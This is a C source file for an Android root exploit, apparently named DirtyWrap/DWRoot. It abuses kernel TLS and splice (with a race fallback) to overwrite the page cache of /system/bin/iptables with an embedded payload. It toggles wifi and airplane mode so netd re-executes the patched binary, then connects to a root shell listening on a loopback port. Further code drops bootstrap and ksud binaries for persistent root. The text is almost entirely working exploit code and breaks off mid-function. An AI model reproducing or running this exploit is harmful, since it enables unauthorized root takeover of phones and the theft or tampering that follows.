
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <linux/tls.h>
#include <sys/wait.h>
#include <arpa/inet.h>
#include <sys/file.h>
#include <sys/time.h>
#include <limits.h>
#include "dw_race.h"
#include "dw_log.h"

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define DEADMAN_PORT 45678
#define DW_STAGE_DIR "/data/local/tmp/dwroot"
#define SNAP_META_PATH DW_STAGE_DIR "/iptables.meta"
#define SNAP_DATA_PATH DW_STAGE_DIR "/iptables.orig"
#define SNAP_AUTH_PATH DW_STAGE_DIR "/iptables.auth"
#define LOCK_PATH DW_STAGE_DIR "/exploit.lock"
#define SNAP_MAGIC 0x4457534eU /* "DWSN" */
#define SNAP_VERSION 2U

struct snap_meta {
    uint32_t magic;
    uint32_t version;
    char     path[128];
    uint64_t off;
    uint64_t len;
    uint64_t data_hash;
};
static uint64_t snapshot_hash(const unsigned char *data, size_t len) {
    uint64_t h = 1469598103934665603ULL;
    for (size_t i = 0; i < len; i++) {
        h ^= data[i];
        h *= 1099511628211ULL;
    }
    return h;
}

/* Runtime-resolved target (dynamic per device): default /system/bin/iptables.
 * ELF entry offset is parsed from the target's ELF header at runtime; there is
 * no device-specific offset fallback. */
static char   g_target_path[128] = "/system/bin/iptables";
static unsigned long g_target_off = 0;
static const unsigned char k_auth_marker[16] = {
    'D','W','A','U','T','H','_','V','1','_','0','0','0','0','0','0'
};

static int write_file(const char *path, const unsigned char *data, size_t len, mode_t mode);
static int read_exact_fd(int fd, void *data, size_t len) {
    size_t done = 0;
    while (done < len) {
        ssize_t n = read(fd, (unsigned char *)data + done, len - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}
extern const unsigned char g_payload_start[], g_payload_end[];

static int elf_entry_offset(const char *path, unsigned long *out_off) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    struct stat st;
    if (fstat(fd, &st) != 0) { close(fd); return -1; }
    unsigned char hdr[64];
    if (pread(fd, hdr, sizeof(hdr), 0) != (ssize_t)sizeof(hdr)) { close(fd); return -1; }
    if (hdr[0] != 0x7f || hdr[1] != 'E' || hdr[2] != 'L' || hdr[3] != 'F' ||
        hdr[4] != 2 || hdr[5] != 1) { close(fd); return -1; } /* ELF64 little-endian */
    uint16_t e_machine;
    memcpy(&e_machine, hdr + 18, 2);
    if (e_machine != 183) { close(fd); return -1; } /* EM_AARCH64 */
    uint64_t e_entry, e_phoff;
    uint16_t e_phentsize, e_phnum;
    memcpy(&e_entry, hdr + 24, 8);
    memcpy(&e_phoff, hdr + 32, 8);
    memcpy(&e_phentsize, hdr + 54, 2);
    memcpy(&e_phnum, hdr + 56, 2);
    if (e_phentsize != 56 || e_phoff > (uint64_t)st.st_size ||
        (uint64_t)e_phnum * e_phentsize > (uint64_t)st.st_size - e_phoff) {
        close(fd); return -1;
    }
    unsigned char ph[56];
    for (int i = 0; i < e_phnum; i++) {
        if (pread(fd, ph, sizeof(ph), (off_t)(e_phoff + (uint64_t)i * e_phentsize)) != (ssize_t)sizeof(ph)) break;
        uint32_t p_type, p_flags;
        memcpy(&p_type, ph, 4);
        memcpy(&p_flags, ph + 4, 4);
        if (p_type != 1 || !(p_flags & 1)) continue; /* PT_LOAD, PF_X */
        uint64_t p_offset, p_vaddr, p_filesz;
        memcpy(&p_offset, ph + 8, 8);
        memcpy(&p_vaddr, ph + 16, 8);
        memcpy(&p_filesz, ph + 32, 8);
        if (p_vaddr + p_filesz < p_vaddr || p_offset > (uint64_t)st.st_size ||
            p_filesz > (uint64_t)st.st_size - p_offset) continue;
        if (e_entry >= p_vaddr && e_entry - p_vaddr < p_filesz) {
            uint64_t file_off = p_offset + (e_entry - p_vaddr);
            if (file_off > ULONG_MAX) break;
            *out_off = (unsigned long)file_off;
            close(fd);
            return 0;
        }
    }
    close(fd);
    return -1;
}

static int resolve_target(void) {
    static const char *cands[] = { "/system/bin/iptables", "/system/bin/ip6tables", "/system/bin/iptables-restore" };
    for (size_t i = 0; i < sizeof(cands)/sizeof(cands[0]); i++) {
        unsigned long off = 0;
        if (elf_entry_offset(cands[i], &off) == 0) {
            snprintf(g_target_path, sizeof(g_target_path), "%s", cands[i]);
            g_target_off = off;
            fprintf(stderr, "[*] target resolved: %s entry file offset %#lx\n", g_target_path, g_target_off);
            return 0;
        }
    }
    fprintf(stderr, "[-] cannot parse ELF entry for known iptables targets\n");
    return -1;
}

static size_t payload_len(void) {
    return (size_t)(g_payload_end - g_payload_start);
}

static int pread_target(const char *path, unsigned long off, unsigned char *buf, size_t len) {
    if (len == 0 || len > 4096) return -1;
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = pread(fd, buf, len, (off_t)off);
    close(fd);
    return n == (ssize_t)len ? 0 : -1;
}

static int load_snapshot(struct snap_meta *m, unsigned char *buf, size_t bufsz) {
    int fd = open(SNAP_META_PATH, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) return -1;
    struct snap_meta tmp;
    int rr = read_exact_fd(fd, &tmp, sizeof(tmp));
    close(fd);
    if (rr != 0 || tmp.magic != SNAP_MAGIC ||
        tmp.version != SNAP_VERSION) return -1;
    if (tmp.len == 0 || tmp.len > bufsz || tmp.len > 4096) return -1;
    if (memchr(tmp.path, '\0', sizeof(tmp.path)) == NULL || tmp.path[0] != '/') return -1;
    int dfd = open(SNAP_DATA_PATH, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (dfd < 0) return -1;
    rr = read_exact_fd(dfd, buf, (size_t)tmp.len);
    close(dfd);
    if (rr != 0) return -1;
    if (snapshot_hash(buf, (size_t)tmp.len) != tmp.data_hash) return -1;
    *m = tmp;
    return 0;
}

static int save_snapshot(const char *path, unsigned long off,
                         const unsigned char *data, size_t len) {
    if (len == 0 || len > 4096) return -1;
    mkdir(DW_STAGE_DIR, 0700);
    struct snap_meta m;
    memset(&m, 0, sizeof(m));
    m.magic = SNAP_MAGIC;
    m.version = SNAP_VERSION;
    if (snprintf(m.path, sizeof(m.path), "%s", path) >= (int)sizeof(m.path)) return -1;
    m.off = off;
    m.len = len;
    m.data_hash = snapshot_hash(data, len);
    if (write_file(SNAP_DATA_PATH ".tmp", data, len, 0600) != 0 ||
        rename(SNAP_DATA_PATH ".tmp", SNAP_DATA_PATH) != 0) return -1;
    if (write_file(SNAP_META_PATH ".tmp", (const unsigned char *)&m, sizeof(m), 0600) != 0 ||
        rename(SNAP_META_PATH ".tmp", SNAP_META_PATH) != 0) return -1;
    return 0;
}

static void dw_close_transport(int s, int p[2], int sp[2]) {
    if (p[0] >= 0) close(p[0]);
    if (p[1] >= 0) close(p[1]);
    if (sp[0] >= 0) close(sp[0]);
    if (sp[1] >= 0) close(sp[1]);
    if (s >= 0) close(s);
}

static int dw_open_transport(int *s_out, int p[2], int sp[2]) {
    int s = -1;
    struct timeval tv = { .tv_sec = 3, .tv_usec = 0 };
    p[0] = p[1] = sp[0] = sp[1] = -1;
    s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0) goto fail;
    socklen_t alen = sizeof(a);
    if (getsockname(s, (struct sockaddr *)&a, &alen) < 0 ||
        connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) goto fail;
    if (setsockopt(s, IPPROTO_TCP, TCP_ULP, "tls", 4) < 0) goto fail;
    struct tls12_crypto_info_aes_gcm_128 ci;
    memset(&ci, 0, sizeof(ci));
    ci.info.version = TLS_1_2_VERSION;
    ci.info.cipher_type = TLS_CIPHER_AES_GCM_128;
    if (setsockopt(s, SOL_TLS, TLS_TX, &ci, sizeof(ci)) < 0) goto fail;
    if (pipe(p) < 0) goto fail;
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0) goto fail;
    *s_out = s;
    return 0;
fail:
    dw_close_transport(s, p, sp);
    return -1;
}

static int dw_deterministic_chunk(int target, int s, int p[2], int sp[2],
                                  off_t off, const unsigned char *payload,
                                  size_t n) {
    off_t chunk_off = off;
    int ok = syscall(SYS_splice, target, &chunk_off, p[1], NULL, n, 0) == (ssize_t)n;
    if (ok) ok = syscall(SYS_splice, p[0], NULL, s, NULL, n, SPLICE_F_MORE) == (ssize_t)n;
    if (ok) ok = send(sp[0], "CCCCCCCCCCCCCCCC", 16, 0) == 16;
    if (ok) ok = syscall(SYS_splice, sp[1], NULL, p[1], NULL, 16, 0) == 16;
    if (ok) ok = syscall(SYS_splice, p[0], NULL, s, NULL, 16, SPLICE_F_MORE) == 16;
    if (ok) ok = send(s, payload, n, MSG_MORE) == (ssize_t)n;
    (void)send(s, "Z", 1, 0);
    return ok ? 0 : -1;
}

#define DW_RACE_CHUNK_MAX 15
#define DW_RACE_ATTEMPTS 500

static int dw_write_pagecache(const char *path, off_t off, const unsigned char *payload, size_t plen) {
    int target = open(path, O_RDONLY);
    if (target < 0) { perror("open target"); return 1; }
    unsigned char after[4096];
    if (plen > sizeof(after)) { fprintf(stderr, "payload too big\n"); close(target); return 1; }
    long ps = sysconf(_SC_PAGESIZE);
    if (plen == 0 || plen > sizeof(after) || ps <= 0 || (ps & (ps - 1)) != 0) {
        close(target);
        return 1;
    }
    size_t page_size = (size_t)ps;
    size_t pos = 0;
    size_t next_report = 0;
    while (pos < plen) {
        size_t n = plen - pos;
        size_t left = page_size - ((size_t)(off + (off_t)pos) & (page_size - 1));
        if (n > left) n = left;
        /* Newer kernels (>= 6.5, splice_to_socket) succeed here on the first try. */
        int verified = 0;
        int s = -1, p[2] = {-1, -1}, sp[2] = {-1, -1};
        if (dw_open_transport(&s, p, sp) == 0) {
            if (dw_deterministic_chunk(target, s, p, sp, off + (off_t)pos,
                                       payload + pos, n) == 0 &&
                pread(target, after, n, off + (off_t)pos) == (ssize_t)n &&
                memcmp(after, payload + pos, n) == 0) {
                pos += n;
                verified = 1;
            }
            dw_close_transport(s, p, sp);
        }
        if (verified) continue;

        /* Pre-6.5 kernels: race a helper send against a multi-segment splice.
         * Each race record can carry at most 15 payload bytes. */
        size_t seg_end = pos + n;
        while (pos < seg_end) {
            size_t r = seg_end - pos;
            if (r > DW_RACE_CHUNK_MAX) r = DW_RACE_CHUNK_MAX;
            int wrote = 0;
            int rs = -1, rp[2] = {-1, -1}, rsp[2] = {-1, -1};
            int have_transport = 0;
            struct dw_race_session race_session;
            int have_session = 0;
            for (int attempt = 1; attempt <= DW_RACE_ATTEMPTS && !wrote; attempt++) {
                if (!have_transport) {
                    if (dw_open_transport(&rs, rp, rsp) != 0) continue;
                    have_transport = 1;
                }
                if (!have_session) {
                    if (dw_race_session_start(&race_session, rs) != 0) {
                        dw_close_transport(rs, rp, rsp);
                        have_transport = 0;
                        continue;
                    }
                    have_session = 1;
                }
                int rc = dw_race_session_attempt(
                    &race_session, rsp[0], rsp[1], rp[0], rp[1],
                    off + (off_t)pos, payload + pos, r,
                    dw_race_splice_file_fill, &target, DW_RACE_DEFAULT_DELAY);
                if (rc != 0) {
                    have_session = 0;
                    dw_close_transport(rs, rp, rsp);
                    have_transport = 0;
                    continue;
                }
                unsigned char rb[16];
                if (pread(target, rb, r, off + (off_t)pos) == (ssize_t)r &&
                    memcmp(rb, payload + pos, r) == 0) {
                    pos += r;
                    wrote = 1;
                }
            }
            if (have_session) dw_race_session_stop(&race_session);
            if (have_transport) dw_close_transport(rs, rp, rsp);
            if (!wrote) {
                fprintf(stderr, "DirtyWrap race write/verify failed at %#llx after %d attempts\n",
                        (unsigned long long)(off + (off_t)pos), DW_RACE_ATTEMPTS);
                close(target);
                return 1;
            }
            if (pos >= next_report) {
                fprintf(stderr, "DirtyWrap race progress: %zu/%zu\n", pos, plen);
                next_report = pos + 256;
            }
        }
    }
    close(target);
    return 0;
}

static int connect_45678(int timeout_ms) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv; tv.tv_sec = timeout_ms / 1000; tv.tv_usec = (timeout_ms % 1000) * 1000;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a; memset(&a, 0, sizeof(a)); a.sin_family = AF_INET; a.sin_port = htons(DEADMAN_PORT); a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    return s;
}

static int send_full(int fd, const void *data, size_t len) {
    const unsigned char *p = data;
    size_t done = 0;
    while (done < len) {
        ssize_t n = send(fd, p + done, len - done, 0);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int recv_full(int fd, void *data, size_t len) {
    unsigned char *p = data;
    size_t done = 0;
    while (done < len) {
        ssize_t n = recv(fd, p + done, len - done, 0);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int load_auth(unsigned char token[16]) {
    int fd = open(SNAP_AUTH_PATH, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0) return -1;
    size_t done = 0;
    while (done < 16) {
        ssize_t n = read(fd, token + done, 16 - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { close(fd); return -1; }
        done += (size_t)n;
    }
    close(fd);
    return 0;
}

static int create_auth(unsigned char token[16]) {
    int fd = open("/dev/urandom", O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    size_t done = 0;
    while (done < 16) {
        ssize_t n = read(fd, token + done, 16 - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { close(fd); return -1; }
        done += (size_t)n;
    }
    close(fd);
    return write_file(SNAP_AUTH_PATH, token, 16, 0600);
}

static int build_authenticated_payload(unsigned char *payload, size_t len) {
    unsigned char token[16];
    if (len != payload_len() || len < sizeof(k_auth_marker) ||
        load_auth(token) != 0) return -1;
    memcpy(payload, g_payload_start, len);
    size_t found = 0;
    for (size_t i = 0; i + sizeof(k_auth_marker) <= len; i++) {
        if (!memcmp(payload + i, k_auth_marker, sizeof(k_auth_marker))) {
            memcpy(payload + i, token, sizeof(k_auth_marker));
            found++;
        }
    }
    if (found == 0) {
        fprintf(stderr, "[-] payload authentication marker is missing; rebuild the payload\n");
        return -1;
    }
    return 0;
}

static int connect_payload(char mode, int timeout_ms) {
    int s = connect_45678(timeout_ms);
    if (s < 0) return -1;
    unsigned char token[16];
    if (load_auth(token) != 0 || send_full(s, token, 16) != 0 ||
        send_full(s, &mode, 1) != 0) {
        close(s);
        return -1;
    }
    if (mode == 'P' || mode == 'X') {
        char reply[7];
        size_t need = mode == 'P' ? 6 : 7;
        if (recv_full(s, reply, need) != 0 ||
            memcmp(reply, mode == 'P' ? "DWRDY1" : "DWSTOP1", need) != 0) {
            close(s);
            return -1;
        }
        close(s);
        return mode == 'P' ? -2 : -3;
    }
    return s;
}

static void trigger_once(int round) {
    /* netd only re-forks iptables-restore when the current child exits; toggling wifi
       (connectivity -> netd -> iptables commands) reliably makes the child fail/exit
       on this device, then netd respawns it from the page cache we just overwrote. */
    switch (round % 4) {
        case 0: system("svc wifi disable >/dev/null 2>&1"); break;
        case 1: system("svc wifi enable >/dev/null 2>&1"); break;
        case 2: system("cmd connectivity airplane-mode disable >/dev/null 2>&1"); break;
        default: system("cmd connectivity airplane-mode enable >/dev/null 2>&1"); break;
    }
}

static int read_global_setting(const char *name) {
    char cmd[128], value[32];
    snprintf(cmd, sizeof(cmd), "settings get global %s 2>/dev/null", name);
    FILE *f = popen(cmd, "r");
    if (!f || !fgets(value, sizeof(value), f)) {
        if (f) pclose(f);
        return -1;
    }
    pclose(f);
    if (value[0] == '0') return 0;
    if (value[0] == '1') return 1;
    return -1;
}

static void restore_connectivity(int wifi, int airplane) {
    if (airplane >= 0) {
        char cmd[128];
        snprintf(cmd, sizeof(cmd),
                 "settings put global airplane_mode_on %d >/dev/null 2>&1; "
                 "cmd connectivity airplane-mode %s >/dev/null 2>&1",
                 airplane, airplane ? "enable" : "disable");
        (void)system(cmd);
    }
    if (wifi >= 0) {
        char cmd[96];
        snprintf(cmd, sizeof(cmd), "svc wifi %s >/dev/null 2>&1",
                 wifi ? "enable" : "disable");
        (void)system(cmd);
    }
}

static int listener_up(void) {
    return connect_payload('P', 500) == -2;
}

static int cmd_setup(void) {
    mkdir(DW_STAGE_DIR, 0700);
    if (resolve_target() != 0) {
        fprintf(stderr, "[-] no supported iptables target with a parsable ELF entry; refusing to write at an unknown offset\n");
        return 1;
    }
    const size_t plen = payload_len();
    unsigned char cur[4096];
    unsigned char payload[4096];
    if (plen == 0 || plen > sizeof(cur) ||
        pread_target(g_target_path, g_target_off, cur, plen) != 0) {
        fprintf(stderr, "[-] cannot read %s @ %#lx\n", g_target_path, g_target_off);
        return 1;
    }

    struct snap_meta meta;
    unsigned char snap[4096];
    int have_snap = (load_snapshot(&meta, snap, sizeof(snap)) == 0);
    if (!have_snap && access(SNAP_AUTH_PATH, F_OK) == 0) {
        fprintf(stderr, "[-] snapshot is missing/invalid but an authentication token exists; preserving it. Reboot or recover the snapshot before retrying\n");
        return 1;
    }
    if (!have_snap && create_auth((unsigned char[16]){0}) != 0) {
        fprintf(stderr, "[-] cannot create per-run shell authentication token\n");
        return 1;
    }
    if (plen > sizeof(payload) || build_authenticated_payload(payload, plen) != 0) {
        fprintf(stderr, "[-] cannot prepare authenticated payload (missing token?)\n");
        return 1;
    }
    if (have_snap &&
        (strcmp(meta.path, g_target_path) != 0 ||
         meta.off != (uint64_t)g_target_off || meta.len != (uint64_t)plen)) {
        fprintf(stderr, "[-] stale restore snapshot for %s @ %#llx (len %llu) does not match %s @ %#lx; reboot or remove %s\n",
                meta.path, (unsigned long long)meta.off, (unsigned long long)meta.len,
                g_target_path, g_target_off, SNAP_META_PATH);
        return 1;
    }

    if (memcmp(cur, payload, plen) == 0) {
        if (!have_snap) {
            fprintf(stderr, "[-] %s already contains the payload but no restore snapshot exists; reboot to reset page cache\n", g_target_path);
            return 1;
        }
        fprintf(stderr, "[*] target already patched; reusing restore snapshot\n");
    } else {
        if (!have_snap) {
            if (save_snapshot(g_target_path, g_target_off, cur, plen) != 0) {
                fprintf(stderr, "[-] cannot save restore snapshot to %s\n", SNAP_DATA_PATH);
                return 1;
            }
            fprintf(stderr, "[*] saved original bytes (%zu) to %s\n", plen, SNAP_DATA_PATH);
        } else if (memcmp(cur, snap, plen) != 0) {
            fprintf(stderr, "[-] target bytes match neither payload nor saved snapshot; reboot to reset page cache or remove %s\n", SNAP_DATA_PATH);
            return 1;
        }
        fprintf(stderr, "[*] writing embedded payload (%zu bytes) to %s @ %#lx\n", plen, g_target_path, g_target_off);
        if (dw_write_pagecache(g_target_path, g_target_off, payload, plen) != 0) {
            fprintf(stderr, "[-] dw_write failed\n"); return 1;
        }
    }
    fprintf(stderr, "[*] triggering netd to re-exec iptables-restore...\n");
    int saved_wifi = read_global_setting("wifi_on");
    int saved_airplane = read_global_setting("airplane_mode_on");
    int rc = 1;
    for (int i = 0; i < 16; i++) {
        trigger_once(i);
        usleep(700 * 1000);
        if (listener_up()) {
            fprintf(stderr, "[+] authenticated netd root shell is up on 127.0.0.1:%d\n", DEADMAN_PORT);
            rc = 0;
            break;
        }
    }
    restore_connectivity(saved_wifi, saved_airplane);
    if (rc) fprintf(stderr, "[-] listener did not come up (try again)\n");
    return rc;
}

static int cmd_shell(int argc, char **argv) {
    int s = connect_payload('S', 1500);
    if (s < 0) { fprintf(stderr, "[-] cannot authenticate to 127.0.0.1:%d (run setup first?)\n", DEADMAN_PORT); return 1; }
    if (argc > 2) {
        /* one-shot command: join remaining args with spaces and append an exit marker */
        char line[4096]; size_t off = 0;
        unsigned char token[16];
        char nonce[33];
        static const char hex[] = "0123456789abcdef";
        if (load_auth(token) != 0) { close(s); return 1; }
        for (int i = 0; i < 16; i++) {
            nonce[i * 2] = hex[token[i] >> 4];
            nonce[i * 2 + 1] = hex[token[i] & 15];
        }
        nonce[32] = 0;
        for (int i = 2; i < argc; i++) {
            int w = snprintf(line + off, sizeof(line) - off, "%s%s",
                             i > 2 ? " " : "", argv[i]);
            if (w < 0 || (size_t)w >= sizeof(line) - off) {
                fprintf(stderr, "[-] command too long\n"); close(s); return 1;
            }
            off += (size_t)w;
        }
        int w = snprintf(line + off, sizeof(line) - off,
                         "\nprintf '\\n__DW_EXIT_%s__%%d\\n' $?\n", nonce);
        if (w < 0 || (size_t)w >= sizeof(line) - off) {
            close(s); return 1;
        }
        off += (size_t)w;
        if (send_full(s, line, off) != 0) {
            perror("send"); close(s); return 1;
        }
        shutdown(s, SHUT_WR);
        char *output = NULL;
        size_t used = 0, cap = 0;
        char b[4096];
        for (;;) {
            ssize_t n = recv(s, b, sizeof(b), 0);
            if (n < 0 && errno == EINTR) continue;
            if (n <= 0) break;
            if (used + (size_t)n + 1 > cap) {
                size_t next = cap ? cap * 2 : 8192;
                char *p = realloc(output, next);
                if (!p) { free(output); close(s); return 1; }
                output = p; cap = next;
            }
            memcpy(output + used, b, (size_t)n);
            used += (size_t)n;
        }
        close(s);
        if (!output) return 1;
        output[used] = 0;
        char *marker = NULL;
        char expected[52];
        snprintf(expected, sizeof(expected), "__DW_EXIT_%s__", nonce);
        for (char *p = output; (p = strstr(p, expected)) != NULL; p++) marker = p;
        if (!marker) { fwrite(output, 1, used, stdout); free(output); return 1; }
        int status = atoi(marker + strlen(expected));
        fwrite(output, 1, (size_t)(marker - output), stdout);
        free(output);
        return status & 0xff;
    }
    /* interactive: relay stdin->socket and socket->stdout */
    int in = 0, out = 1;
    fd_set rfds; int maxfd = s > in ? s : in;
    char b[4096];
    for (;;) {
        FD_ZERO(&rfds); FD_SET(in, &rfds); FD_SET(s, &rfds);
        int r = select(maxfd + 1, &rfds, NULL, NULL, NULL);
        if (r < 0 && errno == EINTR) continue;
        if (r <= 0) break;
        if (FD_ISSET(in, &rfds)) {
            ssize_t n = read(in, b, sizeof(b)); if (n <= 0) { shutdown(s, SHUT_WR); break; }
            if (send_full(s, b, (size_t)n) != 0) break;
        }
        if (FD_ISSET(s, &rfds)) {
            ssize_t n = recv(s, b, sizeof(b), 0); if (n <= 0) break;
            fwrite(b, 1, n, stdout); fflush(stdout);
        }
    }
    /* drain */
    ssize_t n; while ((n = recv(s, b, sizeof(b), 0)) > 0) fwrite(b, 1, n, stdout);
    close(s); return 0;
}

static int cmd_restore(void) {
    struct snap_meta meta;
    unsigned char snap[4096];
    if (load_snapshot(&meta, snap, sizeof(snap)) != 0) {
        fprintf(stderr, "[-] no valid restore snapshot at %s; reboot to reset the page cache\n", SNAP_META_PATH);
        return 1;
    }
    const size_t plen = payload_len();
    unsigned char payload[4096];
    if (plen > sizeof(payload) || build_authenticated_payload(payload, plen) != 0) {
        fprintf(stderr, "[-] cannot authenticate/restore this payload\n");
        return 1;
    }
    if (meta.len != (uint64_t)plen) {
        fprintf(stderr, "[-] restore snapshot length %llu does not match payload length %zu\n",
                (unsigned long long)meta.len, plen);
        return 1;
    }
    unsigned char cur[4096];
    if (pread_target(meta.path, (unsigned long)meta.off, cur, plen) != 0) {
        fprintf(stderr, "[-] cannot read %s @ %#llx\n", meta.path, (unsigned long long)meta.off);
        return 1;
    }
    if (memcmp(cur, snap, plen) == 0) {
        if (listener_up() && connect_payload('X', 1500) != -3) {
            fprintf(stderr, "[-] original bytes are present but the authenticated listener did not stop\n");
            return 1;
        }
        fprintf(stderr, "[+] %s already matches saved original bytes; nothing to restore\n", meta.path);
        return 0;
    }
    if (memcmp(cur, payload, plen) != 0) {
        fprintf(stderr, "[-] %s @ %#llx does not contain the expected payload; refusing to overwrite (snapshot %s)\n",
                meta.path, (unsigned long long)meta.off, SNAP_DATA_PATH);
        return 1;
    }
    /* Authenticated control mode stops the listener and its Ping parent. If no
     * listener is up (e.g. setup failed before netd re-exec), there is nothing
     * to stop and the page-cache snapshot can be restored directly. */
    if (listener_up()) {
        if (connect_payload('X', 1500) != -3) {
            fprintf(stderr, "[-] authenticated listener shutdown failed; aborting restore\n");
            return 1;
        }
        usleep(800 * 1000);
    } else {
        fprintf(stderr, "[!] payload listener not reachable; restoring page cache without shutdown\n");
    }
    /* 2) write the saved original bytes back to the page cache */
    fprintf(stderr, "[*] restoring saved original bytes (%llu) to %s @ %#llx\n",
            (unsigned long long)meta.len, meta.path, (unsigned long long)meta.off);
    if (dw_write_pagecache(meta.path, (off_t)meta.off, snap, (size_t)meta.len) != 0) {
        fprintf(stderr, "[-] restore failed\n"); return 1;
    }
    unsigned char after[4096];
    if (pread_target(meta.path, (unsigned long)meta.off, after, plen) == 0 &&
        memcmp(after, snap, plen) == 0) {
        fprintf(stderr, "[+] restore verified for %s\n", meta.path);
    } else {
        fprintf(stderr, "[!] restore verification failed for %s; reboot required\n", meta.path);
        return 1;
    }
    if (listener_up()) {
        fprintf(stderr, "[-] payload listener persisted after restore; reboot required\n");
        return 1;
    }
    return 0;
}


/* ---- stage-1 embedded blobs (DWRoot chain) ---- */
asm(
    ".section .rodata\n"
    ".global g_payload_start\n.global g_payload_end\n"
    "g_payload_start:\n.incbin \"blobs/netd_payload.bin\"\n"
    "g_payload_end:\n"
    ".global g_bootstrap_start\n.global g_bootstrap_end\n"
    "g_bootstrap_start:\n.incbin \"blobs/bootstrap\"\n"
    "g_bootstrap_end:\n"
    ".global g_ksud_start\n.global g_ksud_end\n"
    "g_ksud_start:\n.incbin \"blobs/ksud\"\n"
    "g_ksud_end:\n"
);
extern const unsigned char g_bootstrap_start[], g_bootstrap_end[];
extern const unsigned char g_ksud_start[], g_ksud_end[];

static int write_file(const char *path, const unsigned char *data, size_t len, mode_t mode) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_NOFOLLOW | O_CLOEXEC, mode);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", path, strerror(errno)); return -1; }
    struct stat st;
    if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode)) { close(fd); return -1; }
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { fprintf(stderr, "[-] write %s: %s\n", path, strerror(errno)); close(fd); return -1; }
        off += (size_t)n;
    }
    int rc = 0;
    if (fchmod(fd, mode) != 0 || fsync(fd) != 0) rc = -1;
    if (close(fd) != 0) rc = -1;
    return rc;
}

static int detect_kmi_name(char *out, size_t outsz) {
    struct utsname u;
    int maj = 0, min = 0, andr = 0;
    if (uname(&u) != 0 || sscanf(u.release, "%d.%d", &maj, &min) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (m) {
        andr = atoi(m + 7);
    } else {
        FILE *f = popen("getprop ro.vendor.build.version.release", "r");
        if (!f) return -1;
        char v[16] = {0};
        if (!fgets(v, sizeof(v), f)) { pclose(f); return -1; }
        pclose(f);
        andr = atoi(v);
    }
    if (andr <= 0) return -1;
    snprintf(out, outsz, "android%d-%d.%d", andr, maj, min);
    return 0;
}

static int stage1_prepare(void) {
    mkdir(DW_STAGE_DIR, 0700);
    char path[256];
    snprintf(path, sizeof(path), "%s/bootstrap", DW_STAGE_DIR);
    if (write_file(path, g_bootstrap_start, (size_t)(g_bootstrap_end - g_bootstrap_start), 0755) != 0) return -1;
    snprintf(path, sizeof(path), "%s/ksud", DW_STAGE_DIR);
    if (write_file(path, g_ksud_start, (size_t)(g_ksud_end - g_ksud_start), 0755) != 0) return -1;
    snprintf(path, sizeof(path), "%s/dwroot.conf", DW_STAGE_DIR);
    char conf[256];
    char kmi[32] = "";
    if (detect_kmi_name(kmi, sizeof(kmi)) != 0) kmi[0] = '\0';
    snprintf(conf, sizeof(conf),
        "su_manager=com.sukisu.nova\n"
        "kmi=%s\n"
        "allow_shell=1\n"
        "soft_reboot=0\n"
        "set_ro=0\n"
        "disable_modules=0\n", kmi);
    if (kmi[0])
        fprintf(stderr, "[*] detected KMI: %s\n", kmi);
    else
        fprintf(stderr, "[!] cannot detect KMI from uname; leaving it empty (ksud will auto-detect)\n");
    if (write_file(path, (const unsigned char *)conf, strlen(conf), 0666) != 0) return -1;
    fprintf(stderr, "[+] stage files written to %s (bootstrap=%zu ksud=%zu)\n",
            DW_STAGE_DIR, (size_t)(g_bootstrap_end - g_bootstrap_start),
            (size_t)(g_ksud_end - g_ksud_start));
    return 0;
}

extern int exp_dw_main(int argc, char **argv);

static int run_stage1(void) {
    if (stage1_prepare() != 0) {
        fprintf(stderr, "[-] stage1 file preparation failed\n");
        return 1;
    }
    fprintf(stderr, "[*] running stage 1 (DWRoot chain)...\n");
    char a0[] = "dwroot", a1[] = DW_STAGE_DIR;
    char *av[3] = { a0, a1, NULL };
    int rc = exp_dw_main(2, av);
    if (rc != 0) {
        fprintf(stderr, "[-] stage 1 returned %d\n", rc);
        return 1;
